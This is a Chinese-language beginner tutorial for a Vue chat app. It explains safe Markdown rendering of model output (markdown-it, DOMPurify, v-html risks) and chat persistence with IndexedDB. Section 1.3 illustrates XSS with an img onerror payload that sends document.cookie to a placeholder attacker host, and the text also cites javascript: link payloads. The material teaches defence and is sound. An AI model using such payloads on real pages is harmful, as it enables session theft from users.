# 小白扫盲 M4：Markdown 与持久化

> 这篇是**零基础版**。看不懂《[Markdown安全讲解.md](./Markdown安全讲解.md)》和《[持久化讲解.md](./持久化讲解.md)》时，先看这篇。
> 目标：读完你能跟人解释「为什么不能直接把模型的回答贴到页面上」，以及「刷新页面为什么记录还在」。

---

## 0. 先认一下这节的三个工种

| 工种 | 是谁 | 干什么 |
|---|---|---|
| **排字工人** | `markdown-it` | 把 `## 标题`、`**粗体**` 这种速记稿，排成真正的 HTML 排版 |
| **安检员** | `DOMPurify` | 检查排好的稿子里有没有夹带危险东西，有就扔掉 |
| **仓库管理员** | `IndexedDB` + `storage.ts` | 把聊天记录搬进浏览器的小仓库，刷新后还能搬回来 |

再加一个**场务**：`useMarkdown.ts`，负责「这道菜刚做过，别重复做」。

---

## 1. 十四个概念，一次讲明白

### 1.1 Markdown 是什么

**比喻**：Markdown 是「速记稿」。你写 `## 标题`，意思是"这是个二级标题"，而不是真的要显示 `##` 两个井号。

**为什么需要**：模型回答里的代码、表格、列表，如果当纯文本显示，就是一堆 ```` ``` ````、`|`、`-` 符号，非常难看。要「看起来专业」，必须把它翻译成排版。

**谁翻译**：`markdown-it`（排字工人）。

### 1.2 `v-html` 是什么，为什么危险

**比喻**：`v-html` 是"把一张纸条直接贴到墙上"。你贴什么墙上就有什么——包括纸条上写的"把门打开"（浏览器会真的执行里面的 `<script>`、`onerror`）。

对比：`{{ msg.content }}` 是"照着纸条念出来"。纸条上写 `<script>` 你就念出"小于 s c r i p t 大于"这几个字，墙上不会有任何东西。

**关键**：`v-html = innerHTML`。Vue 不会帮你转义。**"用了 Vue 就安全"是错觉。**

### 1.3 XSS 是什么

**比喻**：有人在你能贴纸条的墙上，贴了一张"请把家里钥匙交给门口的陌生人"。你家人看到了，照做了。

在网页里：模型输出 `<img src=x onerror="fetch('https://坏人/'+document.cookie)">`，浏览器加载图片失败 → 执行 `onerror` → 把用户的 cookie 发给坏人。

**为什么模型会输出这种东西**：因为用户可以要求它"给我演示一个 XSS 攻击的例子"。模型很听话，就输出了。所以**模型输出 = 用户可控输入 = 不可信**。

### 1.4 `html: false` 是什么

**比喻**：告诉排字工人"稿子里如果有真的 HTML 标签，别当标签，当文字排"。

**它挡不住什么**：排字工人自己会生成 `<a href="...">`（因为 `[点我](链接)` 就要变成链接）。如果链接是 `javascript:alert(1)`，`html: false` 完全不管——那个 `<a>` 是工人自己造的，不是稿子里的。

**所以还需要安检员**（DOMPurify）。

### 1.5 DOMPurify 是什么

**比喻**：海关安检门。它有一张白名单："允许带的东西"（`p`、`a`、`pre`、`table`…），其余一律没收；连"东西里的夹层"（属性）也查：`onerror`、`style`、`javascript:` 全扔。

**为什么不能只靠它**：万一哪天有人把 `html: true` 打开了（想支持内嵌 HTML），危险标签会先进页面，只剩这一层。两层叠加才叫"纵深防御"。

### 1.6 代码围栏（```）没闭合会怎样

**比喻**：你写了一句话开头是中文引号「，但忘了写结尾的」。排版工人看到「之后的所有内容，都会当成"引用里的话"，直到他找到下一个」。

流式输出时，` ```ts ` 刚吐出来、结尾的 ` ``` ` 还没吐出来。于是**整个气泡剩下的内容都被当成代码**，页面看起来像卡在代码模式。

**解法**：渲染前检查"有没有开着的围栏"，有就在末尾补一个。只补这个，别的（粗体 `**`、表格）不补——因为它们没闭合只是"晚一点变粗"，不破坏结构。

### 1.7 高亮（highlight.js）是什么

**比喻**：给排好的稿子里"代码部分"上色。`const` 蓝色、字符串绿色。

**为什么不能全量引**：highlight.js 全量带 190 多种语言，压缩后 900 kB+。我们只注册 8 种常用的（js/ts/json/bash/css/html/md/python），体积压到十分之一。

**遇到不认识的语言**：不报错，降级成"没颜色的纯文本"。

### 1.8 缓存是什么（`useMarkdown`）

**比喻**：一道菜刚做过，放冰箱里。下次要同一道菜，热一下就行，不用重新切菜炒菜。

**为什么必须缓存**：流式输出时，父组件每收到一帧就会重渲染整个列表。一篇文章"解析 + 消毒 + 上色"要 1~3ms，十几条历史消息每帧全算一遍 = 每帧几十毫秒，60fps（每帧 16.7ms）根本不够。

**为什么流式那条不缓存，而是"限频"**：它在变，缓存必然失效。但每帧都算又太贵。折中：**最多每 60ms 算一次**（每秒 16 次）。人眼看不出来，主线程少干 3/4 的活。

### 1.9 `white-space: pre-wrap` 和 HTML 打架

**比喻**：`pre-wrap` 是"稿子上的空格和换行都要原样保留"。但 AI 气泡里现在是**真正的排版结构**（`<p>`、`<pre>`、`<table>`），标签之间的换行和缩进也会被当成"要保留的空白"——于是表格和段落之间出现莫名其妙的大空隙。

**解法**：AI 气泡用 `white-space: normal`（交给 HTML 自己排版），用户气泡保留 `pre-wrap`（用户发的是纯文本，换行要留）。

### 1.10 IndexedDB 是什么

**比喻**：浏览器里的**小仓库**。有货架（表）、有目录（索引），能放很多很多东西（几百 MB 起），存取是"叫管理员帮你搬"（异步，不挡你干活）。

对比 `localStorage`：那是**桌面上一个小抽屉**。容量 5 MB，而且你一开抽屉就得**停下手上所有活**（同步阻塞），里面还只能放纸条（字符串）。

### 1.11 Proxy 为什么不能被"复印机"处理

**比喻**：IndexedDB 存东西要过一台**复印机**（结构化克隆）。它只认"标准格式的纸"。Vue 的响应式对象外面套了一层**塑料膜**（Proxy），复印机会**夹纸**（抛 `DataCloneError`）。

**解法**：复印前把塑料膜撕掉。最简单粗暴的办法是 `JSON.parse(JSON.stringify(x))`——复印一份纯文本版。

（Vue 里叫 `toRaw` 的东西只能撕一层膜，里面套着的还没撕，所以本项目用 JSON 往返。）

### 1.12 脏标记和攒批

**比喻**：
- **脏标记**（`dirtyMessages` 这个 Set）= 一张"待办便签"。改了哪条消息就往便签上写个编号。同一编号写 30 次还是一行（Set 自动去重）。
- **攒批**（250ms 定时器）= "攒够一批再叫快递"。不是每改一次就叫一次快递（那会累死快递员/主线程），而是先攒 250 毫秒，一起送。

### 1.13 `ready` 为什么不 await

**比喻**：开店。**先把门打开让客人进来**（先用空会话渲染界面），**货到了再摆上架**（数据读完再替换）。

如果等货到了才开门，客人要在门口站几十毫秒（IndexedDB 首次打开要时间）——白屏。

代价：客人进来时会看到"货架空着闪一下"。可接受。

### 1.14 "正在思考…"为什么会永远转圈

**比喻**：昨天做到一半的菜，今天不能还挂着"正在做"的牌子。因为厨师今天根本没在炒这道菜。

流到一半刷新页面，库里那条消息状态是 `streaming`。原样恢复 → 界面显示光标 → **但已经没有流在跑了**，状态机再也不会把它推到"完成"。所以读回来要统一改成 `aborted`（已停止）。

---

## 2. 一次点击的完整时间轴（把两个环节串起来）

| 时刻 | 发生了什么 | 谁干的 |
|---|---|---|
| t=0ms | 用户点发送，`send('介绍一下武汉')` | `App.vue` → `stores/chat.ts` |
| t=0ms | 内存里 push 两条消息（user 已完成、ai 是"思考中"） | `stores/chat.ts` |
| t=0ms | `markSession` / `markMessage` 打上脏标记，起 250ms 定时器 | 持久化块 |
| t=0ms | 请求 mock，开始吐字节 | `mock-provider.ts` |
| t≈800ms | 第一个字到达 → 状态变 `streaming`，界面出现光标 | `useChatStream` + `chat-machine` |
| t≈800ms | AI 气泡第一次做 Markdown 渲染：补围栏 → 排字 → 上色 → 消毒 | `useMarkdown` |
| t=800~4000ms | 每帧检查：距上次渲染满 60ms 了吗？没满就沿用旧 HTML | `useMarkdown` |
| t≈4000ms | 收到 `[DONE]`，状态变 `done`，光标消失 | `useChatStream` |
| t≈4000ms | 做**最后一次**渲染（这次不补围栏，因为已经完整） | `useMarkdown` |
| t≈4000ms | `markMessage(ai.id)`：内容定稿，才值得写库 | 持久化块 |
| t≈4250ms | 250ms 到了，`flush()`：一次事务写 1 条会话 + 2 条消息 | `storage.ts` → IndexedDB |
| **t=刷新** | `ready = persist.load()` 开始读库，**但界面不等它** | `stores/chat.ts` |
| t=刷新+0ms | 先用一个空会话渲染（不白屏） | `createSession()` |
| t=刷新+30ms | 数据回来：检查用户有没有先动手（`userActed`）→ 没有 → 整体替换 | `ready` 回调 |
| t=刷新+30ms | 状态 `streaming` → 改成 `aborted`（如果有半截的） | `normalizeOnLoad` |
| t=刷新+30ms | AI 气泡重新渲染 Markdown（缓存是空的，从头算一遍） | `useMarkdown` |

**看这条时间轴要抓住两个"节奏"**：

1. **渲染的节奏**是 60ms（限频），不是每帧。
2. **写库的节奏**是 250ms（攒批）+ "内容定稿"这个事件。

---

## 3. 四个文件逐段讲（它在说啥 / 为什么非写不可 / 删了会怎样）

### 3.1 `closeOpenFence`（markdown.ts:41-58）

```ts
let openMarker: string | null = null
for (const line of source.split('\n')) {
  const match = /^\s{0,3}(`{3,}|~{3,})/.exec(line)
  if (!match) continue
  const marker = match[1]
  if (openMarker === null) openMarker = marker.slice(0, 3)
  else if (marker[0] === openMarker[0]) openMarker = null
}
return openMarker === null ? source : `${source}\n${openMarker}`
```

- **它在说啥**：一行一行扫，遇到 ` ``` ` 就把"开着"记下来，再遇到就把"开着"清掉。扫完还开着，就在末尾补一个。
- **为什么非写不可**：不补的话，流式输出的代码块会吞掉后面所有内容。
- **删了会怎样**：流式到一半，气泡里半篇文章都变成灰底代码。

### 3.2 `createMarkdownRenderer`（markdown.ts:64-94）

```ts
const md = new MarkdownIt({ html: false, linkify: true, breaks: true })
md.set({ highlight: (code, language) => highlightCode(code, language) ?? '' })
```

- **它在说啥**：建一个"排字工人"，配置三条：不许内嵌 HTML、裸链接自动变链接、单个换行也换行。再告诉它"代码块交给高亮模块上色"。
- **为什么非写不可**：`html: false` 是第一层防线；`?? ''` 保证"不认识的语言"会降级成转义文本，而不是崩掉。
- **删了会怎样**：`html: false` 删了 → 第一层防线没了；`highlight` 删了 → 代码块全灰。

### 3.3 `sanitizeHtml`（markdown.ts:132-136）

```ts
const PURIFY_CONFIG = {
  ADD_ATTR: ['target', 'rel'],
  FORBID_TAGS: ['style','form','input','button','textarea','select','iframe','object','embed'],
  FORBID_ATTR: ['style'],
}
export function sanitizeHtml(html) { ensureLinkHook(); return DOMPurify.sanitize(html, PURIFY_CONFIG) }
```

- **它在说啥**：过安检门。`FORBID_TAGS` 是你明说"这些不要"，`ADD_ATTR` 是"这两个别删"（指的是外链的 target/rel）。
- **为什么非写不可**：这是唯一真正拦住 `<img onerror>`、`<iframe>`、`javascript:` 的地方。
- **删了会怎样**：模型输出一个"演示用的攻击代码"，页面就真的被执行了。

### 3.4 `useMarkdown.render`（useMarkdown.ts:48-73）

```ts
if (streaming) {
  const hit = live.get(id)
  if (hit && hit.source === source) return hit.html
  if (hit && now() - hit.at < 60) return hit.html   // 还没到 60ms，沿用上一版
  const html = renderMarkdownSafe(source, { streaming: true })
  live.set(id, { source, html, at: now() })
  return html
}
```

- **它在说啥**：流式时先看缓存；内容没变直接用；内容变了但还没到 60ms 也先用旧的；只有"内容变了 + 超过 60ms"才真算一次。
- **为什么非写不可**：不这么做，长回答时每一帧都在解析整篇文章。
- **删了会怎样**：功能完全正常，但长回答时掉帧（性能问题最难在事后发现）。

### 3.5 `PersistAdapter` 接口（storage.ts:22-29）

```ts
export interface PersistAdapter {
  load(): Promise<PersistSnapshot | null>
  putSessions(sessions: Session[]): Promise<void>
  putMessages(messages: Message[]): Promise<void>
  deleteSession(id: string): Promise<void>
}
```

- **它在说啥**：一份"仓库管理员的行为规范"。谁来当管理员都行，只要会这四件事。
- **为什么非写不可**：node 单测里没有 IndexedDB；隐私模式下浏览器也禁用 IndexedDB。有了接口，可以换一个"内存版管理员"顶上。
- **删了会怎样**：所有测试都得跑在浏览器里（慢 10 倍），隐私模式下整个应用白屏。

### 3.6 `toPlain`（storage.ts:32-34）

```ts
function toPlain<T>(value: T): T { return JSON.parse(JSON.stringify(value)) as T }
```

- **它在说啥**：撕掉塑料膜再复印。
- **为什么非写不可**：IndexedDB 遇到 Vue 的 Proxy 会抛 `DataCloneError`。
- **删了会怎样**：一发消息就报错，而且这个错误在单测里**测不出来**（单测用的是内存管理员，它不挑对象格式）。

### 3.7 `scheduleFlush` / `flush`（chat.ts:380-422）

```ts
let flushTimer: ReturnType<typeof setTimeout> | null = null
function scheduleFlush() {
  if (flushTimer !== null) return
  flushTimer = setTimeout(() => { flushTimer = null; void flush() }, 250)
}
```

- **它在说啥**：改一次不写一次，先记便签；250ms 后统一叫快递。已经在排队了就不重复排。
- **为什么非写不可**：流式时每秒几十次写入会把主线程占满。
- **删了会怎样**：功能正常，但流式明显卡顿；而且"每帧一次事务"在低端机上是灾难。

### 3.8 `ready`（chat.ts:434-451）

```ts
const ready = (async () => {
  if (!persist) return
  const snapshot = await persist.load()
  if (!snapshot) return
  if (userActed || persistSuspended) return   // 用户已经动手了 / 压测中 → 不许覆盖
  ...
})()
```

- **它在说啥**：偷偷把库里的东西搬回来。搬回来之前先问一句"用户有没有已经动手"。
- **为什么非写不可**：`userActed` 是防"慢半拍的数据覆盖用户刚发的消息"。
- **删了会怎样**：网速慢/库大时，用户发完消息，历史数据一到把他消息冲掉——最难复现的那类 bug。

---

## 4. 报错 → 真正原因翻译表

| 你看到的 | 真正原因 | 怎么办 |
|---|---|---|
| `DataCloneError: Failed to execute 'put' on 'IDBObjectStore'` | 把 Vue 的 Proxy 直接塞进了 IndexedDB | 写之前 `toPlain()` |
| `document is not defined`（跑 markdown 测试时） | 默认 node 环境没有 DOM，DOMPurify 要 DOM | 文件首行加 `// @vitest-environment jsdom` |
| `indexedDB is not defined`（跑 store 测试时） | node 没有 IndexedDB | 测试注入 `createMemoryAdapter()` |
| `error TS2693: 'MarkdownIt' only refers to a type...` / "不能 new" | markdown-it v15 的默认导出类型写法变了 | 用 `InstanceType<typeof MarkdownIt>` 取实例类型 |
| 代码块整段变灰、后面内容全在代码里 | 流式围栏没闭合 | 调 `closeOpenFence()` |
| 气泡里出现 `<img ...>` 字面文本 | 渲染正常，但没高亮也没排版 → 检查是不是走了 `{{ }}` | 确认模板用的是 `v-html="renderBody(...)"` |
| 表格/段落之间大段空白 | AI 气泡还带 `white-space: pre-wrap` | 改成 `normal`，只在用户气泡保留 `pre-wrap` |
| 外链点了在同页打开、把会话顶掉 | `target` 被 DOMPurify 删了 | `ADD_ATTR: ['target','rel']` |
| 链接里 `javascript:alert(1)` 真的执行 | 消毒被绕过/顺序错了 | 必须"先渲染再消毒"，出口只留 `renderMarkdownSafe` |
| 刷新后消息全没了 | 写入是异步的，页面关得太快 | 关键动作后 `void flush()`（彻底解决要 `visibilitychange`） |
| 刷新后一直显示"正在思考…" | 库里 `streaming` 被原样恢复 | `normalizeOnLoad` 改成 `aborted` |
| 左侧一串「新对话」空壳 | 空会话也落库了 | `flush()` 过滤 `messages.length > 0` |
| 打开页面白屏几十毫秒 | `await load()` 挡住了首屏 | `ready` 不 await，先渲染空会话 |
| 压测的 5000 条出现在正常会话里 | seed 会话被落库 | `persistSuspended = true` |
| 长回答流式时掉帧 | 每帧全量解析 + 消毒 + 高亮 | 缓存 + 60ms 限频 |
| 重试后气泡还显示上一轮内容 | 缓存没清 | `markdown.clear(id)` |

---

## 5. 自测题（先自己想，再点开）

**1. 为什么 `{{ msg.content }}` 安全，`v-html="msg.content"` 不安全？**

<details><summary>答案</summary>

`{{ }}` 是**文本插值**：内容全部当文字，`<script>` 会显示成"小于 s c r i p t 大于"。
`v-html` 就是 `el.innerHTML = ...`：内容会被当成 HTML 解析，标签变成真元素，事件属性（`onerror`）会真的执行。

</details>

**2. 已经有 DOMPurify 了，为什么还要 `html: false`？**

<details><summary>答案</summary>

纵深防御。只靠 DOMPurify 时，一旦有人为了"支持内嵌 HTML"把 `html: true` 打开，危险标签就先进 DOM 了，只剩一层。两层成本几乎为零，任何一层失手都不至于全崩。

</details>

**3. 为什么消毒必须做在渲染"之后"？**

<details><summary>答案</summary>

因为要检查的东西（`<a>` 标签、`href` 属性、`javascript:` 协议）**只在 HTML 阶段才存在**。先消毒 Markdown 文本，markdown-it 之后照样会生成危险 HTML。

</details>

**4. 流式时为什么只补代码围栏，不补 `**`？**

<details><summary>答案</summary>

因为只有围栏没闭合会**破坏整篇结构**（吞掉后面所有内容）。`**` 没闭合，markdown-it 会老实显示成字面量 `**`，视觉上只是"晚一点变粗"，不影响布局。流式渲染只修会破坏结构的问题，修得越多越不可预测。

</details>

**5. 为什么已完成的消息要缓存，流式的反而只"限频"？**

<details><summary>答案</summary>

已完成的不再变，缓存永远有效；流式的每秒都在变，缓存必然失效，所以只能用"最多每 60ms 算一次"来降频。一个是"省重复计算"，一个是"省频率"。

</details>

**6. 为什么不用 `localStorage` 存聊天记录？**

<details><summary>答案</summary>

① 同步 API 会阻塞主线程；② 容量只有 5 MB 左右；③ 只能存字符串，每次读写都要 JSON 往返；④ 没有索引，查"某个会话的消息"只能全量读再 filter。

</details>

**7. 为什么 IndexedDB 存不了 Vue 的响应式对象？**

<details><summary>答案</summary>

Vue 3 的响应式对象是 **Proxy**。IndexedDB 用结构化克隆算法复制对象，Proxy 不在它的白名单里，直接抛 `DataCloneError`。要先用 `JSON.parse(JSON.stringify(x))`（或 `toRaw`）转成普通对象。

</details>

**8. 为什么写入要攒 250ms，而不是改一次写一次？**

<details><summary>答案</summary>

流式时 60fps 就是每秒 60 次事务，主线程会被写库占满。攒批把"多少次改动"压成"多少次事务"，一条回答只有 2 次事务（user + ai 定稿）。

</details>

**9. 为什么 `ready` 不 await？**

<details><summary>答案</summary>

IndexedDB 首次打开要几十毫秒，等它 = 白屏几十毫秒。先用空会话渲染界面，数据回来再整体替换。代价是会闪一下，比白屏好。

</details>

**10. 为什么读回来要把 `streaming` 改成 `aborted`？**

<details><summary>答案</summary>

因为已经没有流在跑了，状态机再也不会把它推到 `done`，界面会永远显示"正在思考…"的光标。改成 `aborted`（已停止）是诚实的：这一轮确实被中断了，而且 `aborted` 是终态，可以重试。

</details>

---

## 6. 三个"一分钟能做完"的小实验

1. **看消毒真的在工作**：把 `createMarkdownRenderer` 里的 `html: false` 改成 `true`，跑 `pnpm exec vitest run src/core/markdown.spec.ts` → **测试还是绿的**。这说明第二层（DOMPurify）真的独立挡住了攻击。
2. **看围栏补全真的有用**：把 `renderMarkdownHtml` 里的 `options.streaming ? closeOpenFence(source) : source` 改成 `source`，跑同一个测试文件 → "未闭合围栏"那条红。
3. **看攒批真的在攒**：把 `scheduleFlush` 的 `250` 改成 `0`，在浏览器里发一条长回答，用 Performance 面板录 5 秒 → 会看到大量短的"写入"任务把主线程切碎。

---

## 7. 一句话记住这节

> **渲染要过两道门（`html:false` + 消毒），流式要补围栏，性能要缓存 + 限频；存储要撕 Proxy 薄膜、要攒批、要防晚到的数据覆盖用户操作。**

---

## 8. 接下来看哪篇

- 想看**面试怎么说** → 《[Markdown安全讲解.md](./Markdown安全讲解.md)》第七节、《[持久化讲解.md](./持久化讲解.md)》第七节
- 想复习 M1~M3 → 《[小白扫盲-M1-从字节到文字.md](./小白扫盲-M1-从字节到文字.md)》《[小白扫盲-M2-状态机与多会话.md](./小白扫盲-M2-状态机与多会话.md)》《[小白扫盲-M3-虚拟列表.md](./小白扫盲-M3-虚拟列表.md)》
- 想接着做 M5（接真接口 + 部署）→ 《[实施手册.md](./实施手册.md)》M5 一节
